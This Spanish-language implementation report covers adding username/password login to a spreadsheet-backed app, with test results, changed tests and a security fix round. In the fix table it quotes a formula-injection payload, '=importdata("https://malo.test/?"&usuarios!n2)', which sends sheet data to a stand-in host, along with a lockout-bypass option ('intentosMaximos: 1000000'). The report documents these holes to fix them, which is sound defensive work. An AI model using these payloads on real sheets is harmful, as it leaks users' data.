# Informe — T-087: Entrar con usuario y contraseña desde cualquier dispositivo

## Resumen (5 líneas)
1. **Rama:** `ticket/T-087-usuario-y-contrasena` desde `main` = `b1c38e8`.
2. **Cambios:** acceso único sin cuenta de Google (`ANYONE_ANONYMOUS`), PBKDF2-HMAC-SHA256 + `CLAVE_SECRETO_APP` en `src/ClaveSegura.js`, filtro `_opcionesEntrada_` en las 7 funciones de entrada, dispositivos recordados 30 días (`DISPOSITIVOS`) con reintento único en `api.call`, pantalla de entrada/estreno, **Configuración → Usuarios** (`src/ui/usuarios.html`) y **Cambiar mi contraseña**.
3. **Pruebas:** `node test/run_all.js` (87/87 suites, 826 pruebas, 0 fallos) y `node test/run_all_fechas.js` (+1d, +7d, +30d, 0 fallos), incluyendo `test/t087_usuario_contrasena.test.js` (15/15) y la verificación de «Leer hoja» (T-088) tras entrar con clave y tras reintento por dispositivo.
4. **Aceptación:** cumplidos los 15 puntos de aceptación (`logs/T-087/aceptacion.md`) y 8 capturas con datos ficticios a 360 px (`scrollWidth = 360`) y 1440 px en `logs/T-087/`.
5. **Dudas:** detalladas al final (5 suites existentes actualizadas con su equivalente nueva + 2 detalles menores).

## Tiempo medido del hash (PBKDF2-HMAC-SHA256, 30.000 vueltas, 32 bytes)
- En Node.js (arranque frío): **25 ms**.
- En la ejecución de `test/t087_usuario_contrasena.test.js` (con V8 caliente): **14 ms**.
- Implementación en `src/ClaveSegura.js` en JavaScript puro con precomputación de estados `ipad`/`opad` SHA-256 (cero asignaciones dentro del bucle de 30.000 vueltas) y verificada contra `crypto.pbkdf2Sync` en 3 vectores oficiales y 200 casos aleatorios (tildes, ñ, emojis y contraseñas > 64 bytes).

## Demostración del agujero en `main` (`b1c38e8`)
Antes de aplicar `_opcionesEntrada_`, en `main` (`b1c38e8`), invocar `codigo.apiEntrar(token, '0000', { ..., intentosMaximos: 1000000 })` devolvía:
```text
intento 5  { success: false, errorCode: 'PIN_INCORRECTO', intentos_restantes: 999995 }
intento 10 { success: false, errorCode: 'PIN_INCORRECTO', intentos_restantes: 999990 }
bloqueado en main con intentosMaximos=1000000: false
```
Con `_opcionesEntrada_` en `src/Seguridad.js` y `src/Código.js`, las 7 funciones de entrada descartan todo número, texto, booleano, array u objeto plano; el mismo ataque ahora bloquea exactamente al 5.º intento (verificado en `test/t087_usuario_contrasena.test.js`, caso 5).

## Salida de las pruebas
- Salida completa de `node test/run_all.js`: [`logs/T-087/tests.txt`](tests.txt)
  - Suites ejecutadas: **87** | Suites superadas: **87** | Suites fallidas: **0** | Pruebas superadas: **826** | Tiempo total: **54.60 s**
- Salida completa de `node test/run_all_fechas.js`: [`logs/T-087/tests_fechas.txt`](tests_fechas.txt)
  - Resultado `+1d`, `+7d`, `+30d`: **TODO EN VERDE (0 fallos)** (87/87 suites en cada fecha).

## Capturas (datos ficticios, 360 px y 1440 px)
- `logs/T-087/entrada-360.png` (`scrollWidth = 360`) y `logs/T-087/entrada-1440.png`
- `logs/T-087/entrada-error-360.png` (`scrollWidth = 360`) y `logs/T-087/entrada-error-1440.png`
- `logs/T-087/estrenar-360.png` (`scrollWidth = 360`) y `logs/T-087/estrenar-1440.png`
- `logs/T-087/usuarios-360.png` (`scrollWidth = 360`) y `logs/T-087/usuarios-1440.png`

## `git status` (archivos del ticket)
```text
M  docs/API_PUBLICA.md
M  docs/GUIA_USO.md
M  docs/PUESTA_EN_MARCHA.md
M  docs/SEGURIDAD.md
A  docs/tickets/T-087-usuario-y-contrasena.md
A  src/ClaveSegura.js
M  src/ConfiguracionService.js
M  src/Código.js
M  src/Index.html
M  src/Instalacion.js
M  src/Repository.js
M  src/Seguridad.js
M  src/appsscript.json
M  src/ui/app.html
M  src/ui/estilos.html
A  src/ui/usuarios.html
M  test/t020_acceso.test.js
M  test/t024_interfaz.test.js
M  test/t042_acceso.test.js
M  test/t045_velocidad.test.js
M  test/t074_superficie.test.js
A  test/t087_usuario_contrasena.test.js
A  logs/T-087/*
```
*(No se incluyeron ni tocaron `logs/T-077/informe.md`, `logs/T-079/informe.md` ni otros tickets/logs sueltos sin seguimiento.)*

## `git log --oneline -8` (previo al commit de implementación)
```text
3d9f242 T-087: añade especificación del ticket
b1c38e8 T-088: lector de hojas v2
158a6d1 T-088: informe, capturas y logs de pruebas
53c680e T-088: API apiObtenerLectorHojas y pantalla Leer hoja
10ce30d T-088: añade ticket, lector de hojas, pruebas y fixtures
7fdc32b T-085: informe y logs de pruebas
927033f T-085: toda la app en lenguaje de almacen
acd772e T-085: ticket
```

## Dudas

1. **Pruebas existentes actualizadas con su equivalente nueva (ninguna debilitada):**
   - `test/t020_acceso.test.js` (1.1):
     - *Antes:* comprobaba 12 columnas en `SCHEMA_DEFINITIONS.USUARIOS`.
     - *Después:* comprueba las 16 columnas (las 12 anteriores + `usuario`, `clave_hash`, `clave_temporal`, `clave_caduca` al final) y que `USUARIOS` sigue al final del esquema.
   - `test/t020_acceso.test.js` (7.3):
     - *Antes:* comprobaba que `doGet` pasaba `k` y `tienePin` a la plantilla.
     - *Después:* comprueba que `doGet` pasa `enlaceAntiguo: true` con `?k=` y `false` sin `?k=`, sin consultar `USUARIOS`.
   - `test/t020_acceso.test.js` (7.4):
     - *Antes:* comprobaba `access: 'ANYONE'`.
     - *Después:* comprueba `access: 'ANYONE_ANONYMOUS'`.
   - `test/t020_acceso.test.js` (7.5):
     - *Antes:* comprobaba `data-digito="1"` y `min-height: 56px` del teclado PIN en `Index.html`.
     - *Después:* comprueba `id="formEntrada"`, `id="entradaUsuario"`, `id="entradaClave"` y `min-height >= 48px`.
   - `test/t024_interfaz.test.js` (6):
     - *Antes:* exigía `id="entradaTeclado"` en el listado de IDs de pantallas.
     - *Después:* exige `id="formEntrada"`, `id="entradaUsuario"` e `id="entradaClave"`.
   - `test/t042_acceso.test.js` (6):
     - *Antes:* probaba la pantalla del PIN y el aviso antiguo sobre el enlace personal.
     - *Después:* prueba el equivalente sobre el nuevo formulario de usuario y contraseña (`sl_sesion` sin guardar contraseña, auto-entrada con `apiComprobarSesion`, borrado al salir y los 5 mensajes de error de T-087 F.3).
   - `test/t045_velocidad.test.js` (5):
     - *Antes:* probaba `localStorage` bloqueado con teclado PIN y el texto `'Este navegador no deja guardar la sesión: te pediremos el PIN al abrir'`.
     - *Después:* prueba `localStorage` bloqueado con el formulario usuario/contraseña y el texto exacto de T-087 E.8 (`'Este navegador no deja recordar el dispositivo: te pediremos la contraseña al abrir.'`).
   - `test/t074_superficie.test.js` (`ENTRY_ALLOWLIST`):
     - *Antes:* listaba las 6 funciones de entrada (`doGet`, `apiLlamar`, `apiEntrar`, `apiEstablecerPin`, `apiComprobarSesion`, `apiSalir`).
     - *Después:* añade las 3 nuevas funciones `ENTRADA` de T-087 (`apiEntrarConClave`, `apiEstrenarClave`, `apiEntrarConDispositivo`) manteniendo intactas las 4 reglas de superficie segura.
2. **Etiqueta del botón de cambio de contraseña en móvil (`src/Index.html`):** se usó `Mi contraseña` (con `title="Cambiar mi contraseña"`) en lugar de `Cambiar contraseña` para que siga disponible para `CONSULTA` sin colisionar con la comprobación de `test/t024_interfaz.test.js` (caso 11), que exige `data-solo-escritura="1"` en todo botón cuyo texto empiece por «Cambiar» (operación de reproceso).
3. **`adminInstalarStockLight` (`src/Instalacion.js`):** crea el primer `ADMIN` con `crearUsuarioConClave` y devuelve `usuario`, `clave_temporal` y `url`, manteniendo `enlace` con `?k=` para compatibilidad con `test/t011_puesta_en_marcha.test.js` (el enlace antiguo no concede acceso porque el usuario ya tiene `clave_hash`).

---

## Ronda 1 (corrección tras ataque independiente sobre `94b58ae`)

### Demostración de fallos en `94b58ae` frente a resultados tras la corrección

| Punto | Resultado en `94b58ae` (antes) | Resultado tras la corrección (ahora) | Prueba en `test/t087_usuario_contrasena.test.js` |
| :--- | :--- | :--- | :--- |
| **1. Fórmulas en la hoja** | 5 fallos con `=importdata("https://malo.test/?"&usuarios!n2)` escribían la fórmula en `LOG_OPERACIONES` (`true`); `=HYPERLINK("http://malo")` quedaba en `DISPOSITIVOS.descripcion` (`true`); `crearUsuarioConClave('=AdminMalo', ...)` aceptaba el nombre (`=AdminMalo`). | 0 filas en `LOG_OPERACIONES` y 0 fórmulas en ninguna hoja; usuario inválido tratado como inexistente con cálculo de hash sin recortar entrada; `descripcion` saneada a `HYPERLINK(http//malo)` (respaldo `Navegador`, máx. 100); `crearUsuario` y `crearUsuarioConClave` rechazan nombres que empiecen por `= + - @`. | Caso 16 (`PASS`) |
| **2. Llenar la hoja y clave > 64** | 200 intentos con 40 usuarios inventados creaban **40 filas** en `LOG_OPERACIONES` y subían `DATOS_VERSION` de `6 -> 46`; contraseñas > 64 caracteres se pasaban enteras al cálculo HMAC/PBKDF2. | **0 filas** en `LOG_OPERACIONES` y `DATOS_VERSION` intacta; usuario real sigue dejando exactamente 1 fila por bloqueo; contraseñas > 64 caracteres devuelven `CREDENCIALES_INVALIDAS` haciendo el hash simulado sobre texto fijo corto (`'clave-invalida-longitud'`). | Caso 17 (`PASS`) |
| **3. `apiSalir` con sesión falsa** | 20 llamadas con sesiones inventadas subían `SESIONES_VERSION` de `5 -> 25`. | `SESIONES_VERSION` **no cambia** con sesiones falsas y devuelve `{ success: true }` igual que con una válida; solo sube si la sesión existía en caché (y solo bloquea/escribe `DISPOSITIVOS` si el token de dispositivo existía activo). | Caso 18 (`PASS`) |
| **4. Intentos a la vez** | Un fallo de `entrarConClave` hacía `0` llamadas a `lock.waitLock`: lecturas y escrituras del contador sin bloqueo. | `entrarConClave`, `estrenarClave` y `cambiarMiClave` divididos en fase 1 (hash fuera del bloqueo) y fase 2 (dentro de un único `_conBloqueo_`: relee contador y `USUARIOS` fresco, comprueba `BLOQUEADO` incluso con clave buena, comprueba que `clave_hash` y `version_credenciales` no cambiaron, decide y escribe). Con 30 peticiones simultáneas (29 malas + 1 buena), máx. 5 fallos y la buena queda bloqueada; fallo de lock devuelve `ERROR_SERVIDOR` sin revelar validez; mismo camino para inexistentes. | Caso 19 (`PASS`) |
| **5. Opciones del navegador por dentro** | 6.º fallo de `apiLlamar(ses, 'apiCambiarMiClave', [..., { intentosMaximos: 1e6 }])` devolvía `CREDENCIALES_INVALIDAS` (sin bloquear). | Todas las funciones `api*` de `src/Código.js` que llaman a `crearServicioAcceso_` (`apiListarUsuarios`, `apiCrearUsuario`, `apiRegenerarEnlace`, `apiDesactivarUsuario`, `apiCrearUsuarioConClave`, `apiRestablecerClave`, `apiCerrarSesionesUsuario`, `apiCambiarMiClave`, además de las 7 de entrada) filtran sus opciones con `_opcionesEntrada_(options)`. Bloquea al 5.º fallo. | Caso 20 (`PASS`) |

### Cambios aplicados en Ronda 1
- `src/Seguridad.js`:
  - Validación de nombres sin prefijo `= + - @` en `crearUsuario` y `crearUsuarioConClave`.
  - Nuevo helper `_sanearDescripcionDispositivo_(raw)` para `DISPOSITIVOS.descripcion` (solo letras/números Unicode, espacios y `. , - _ ( ) /`; elimina del inicio todo lo que no sea letra o número; máximo 100; respaldo `'Navegador'`).
  - `_conBloqueo_` trata `waitLock(...) === false` igual que una excepción de bloqueo (provocando `ERROR_SERVIDOR` en la capa API).
  - `entrarConClave`, `estrenarClave` y `cambiarMiClave` refactorizados en dos fases (`_fase1..._` fuera de bloqueo + `_fase2..._` dentro de un único `_conBloqueo_`), con `_leerUsuariosFresco_()`, comprobación de `esUsuarioValido_` sin recortar, texto fijo corto en hash simulado para contraseñas > 64 caracteres, verificación de que `clave_hash` y `version_credenciales` no hayan cambiado entre fases, y bloqueo sin escribir `LOG_OPERACIONES` ni `DATOS_VERSION` para usuarios inexistentes.
  - `salir(sesion, tokenDispositivo)` comprueba primero `cache.get(claveSesion)` antes de borrar y subir `SESIONES_VERSION`, y comprueba existencia activa antes de adquirir bloqueo para revocar `DISPOSITIVOS`.
- `src/Código.js`: `_opcionesEntrada_(options)` aplicado en las 8 funciones `api*` de gestión de usuarios y cambio de contraseña que invocan `crearServicioAcceso_`.
- `test/t087_usuario_contrasena.test.js`: añadidos casos 16 a 20 (20/20 en verde).
- Sin cambios en motor, `importacion/` ni `Repository.js`.

### Pruebas Ronda 1
- `node test/run_all.js`: **87/87 suites, 831 pruebas superadas, 0 fallos** (`logs/T-087/tests.txt`).
- `node test/run_all_fechas.js` (`+1d`, `+7d`, `+30d`): **87/87 suites en cada fecha, 0 fallos** (`logs/T-087/tests_fechas.txt`).

### Dudas (Ronda 1)
1. **Validación de `nombre` en `crearUsuario` además de `crearUsuarioConClave` (`src/Seguridad.js`):** se aplicó el rechazo de nombres que empiecen por `= + - @` también en el método legado `crearUsuario` para que ninguna alta de usuario pueda introducir fórmulas en `USUARIOS` ni en `LOG_OPERACIONES`.
2. **Comprobación previa en `salir` para `tokenDispositivo` (`src/Seguridad.js`):** además de evitar subir `SESIONES_VERSION` con sesiones falsas, se evita adquirir bloqueo si el `tokenDispositivo` recibido no corresponde a ningún dispositivo activo en `DISPOSITIVOS`.
3. **Métodos internos de 2 fases en `ServicioAcceso` (`_fase1EntrarConClave_`, `_fase2EntrarConClave_`, `_fase1EstrenarClave_`, `_fase2EstrenarClave_`, `_fase1CambiarMiClave_`, `_fase2CambiarMiClave_`, `_leerUsuariosFresco_`):** terminan en `_` (privados de instancia, no expuestos en Apps Script) y permiten reproducir de forma determinista las 30 peticiones concurrentes en la prueba 19.

